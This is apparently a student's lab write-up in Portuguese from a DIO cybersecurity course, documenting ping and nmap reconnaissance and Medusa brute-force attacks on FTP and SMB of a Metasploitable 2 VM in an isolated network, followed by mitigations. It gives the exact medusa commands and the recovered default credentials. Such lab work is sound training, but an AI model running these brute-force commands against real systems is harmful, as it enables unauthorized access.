# 🛡️ Simulação de Brute Force com Medusa e Kali Linux

[![Status](https://img.shields.io/badge/status-conclu%C3%ADdo-brightgreen?style=for-the-badge)]()
[![Ambiente](https://img.shields.io/badge/ambiente-VirtualBox%20Host--Only-blue?style=for-the-badge)]()
[![Ferramenta](https://img.shields.io/badge/ferramenta-Medusa%20v2.3-orange?style=for-the-badge)]()
[![Plataforma](https://img.shields.io/badge/DIO-Ciberseguran%C3%A7a-purple?style=for-the-badge)]()

Documentação prática do laboratório da **DIO** focado em reconhecimento de rede, testes de autenticação com **Medusa** e análise defensiva em ambiente virtualizado isolado.

> ⚠️ **Aviso Ético e Escopo:** Todos os testes foram executados exclusivamente em laboratório local isolado (rede *Host-Only* no VirtualBox), sem qualquer interação com sistemas externos ou não autorizados.

---

## 📌 Sumário
- [Arquitetura do Laboratório](#-arquitetura-do-laboratório)
- [Resumo dos Achados](#-resumo-dos-achados)
- [Evidências de Execução](#-evidências-de-execução)
- [Mitigações e Boas Práticas](#-mitigações-e-boas-práticas)
- [Lições Aprendidas](#-lições-aprendidas)

---

## 🖥️ Arquitetura do Laboratório

| Componente | Papel | Configuração |
| :--- | :--- | :--- |
| **Kali Linux** | Máquina de ataque / análise | VirtualBox — Rede *Host-Only* |
| **Metasploitable 2** | Alvo vulnerável | `192.168.56.101` — Rede *Host-Only* |
| **Wordlists** | Dicionários de teste (exemplos de lab) | `users.txt` e `pass.txt` |

---

## 📊 Resumo dos Achados

| Serviço | Porta | Módulo Medusa | Resultado | Severidade |
| :--- | :---: | :--- | :--- | :---: |
| **FTP** (`vsftpd 2.3.4`) | `21/tcp` | `ftp` | Credencial válida: `msfadmin` / `msfadmin` | Alta |
| **SMB** (`Samba`) | `139`, `445/tcp` | `smbnt` | Acesso `ADMIN$` com `msfadmin` / `msfadmin` | Crítica |

---

## 🔍 Evidências de Execução

### 1. Conectividade na Rede Isolada
Confirmação de alcance entre o Kali Linux e o alvo (`0%` de perda de pacotes):
```bash
ping -c 4 192.168.56.101
```
![Teste de Ping](imagens/ping.png)

### 2. Reconhecimento de Serviços
Identificação de portas abertas e versões no alvo:
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
![Resultado do Nmap](imagens/nmap.png)

### 3. Ataque de Brute Force — FTP
Teste de autenticação concorrente com 6 *threads*:
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```
![Medusa FTP](imagens/medusa.jpg)

### 4. Validação Manual do Acesso FTP
Confirmação de login (`230 Login successful`) via cliente nativo:
```bash
ftp 192.168.56.101
```
![Login FTP](imagens/ftp.png)

### 5. Ataque de Brute Force — SMB
Teste contra compartilhamentos de rede (`ADMIN$`):
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M smbnt -t 4
```
![Medusa SMB](imagens/smbnt.jpg)

---

## 🛡️ Mitigações e Boas Práticas
- **Credenciais e MFA:** Eliminar senhas padrão, exigir complexidade e ativar autenticação multifator (MFA) sempre que possível.
- **Proteção contra tentativas:** Aplicar *rate limiting*, bloqueio temporário por falhas e monitoramento (ex.: **Fail2Ban**).
- **Criptografia e segmentação:** Substituir FTP por **SFTP/FTPS**, restringir o acesso a `ADMIN$`/SMB e manter ambientes vulneráveis isolados.

---

## 💡 Lições Aprendidas
- Credenciais padrão em serviços expostos permitem acesso rápido mesmo com *wordlists* curtas.
- Validar o acesso manualmente após o *brute force* evita falsos positivos e ajuda a entender o impacto real.
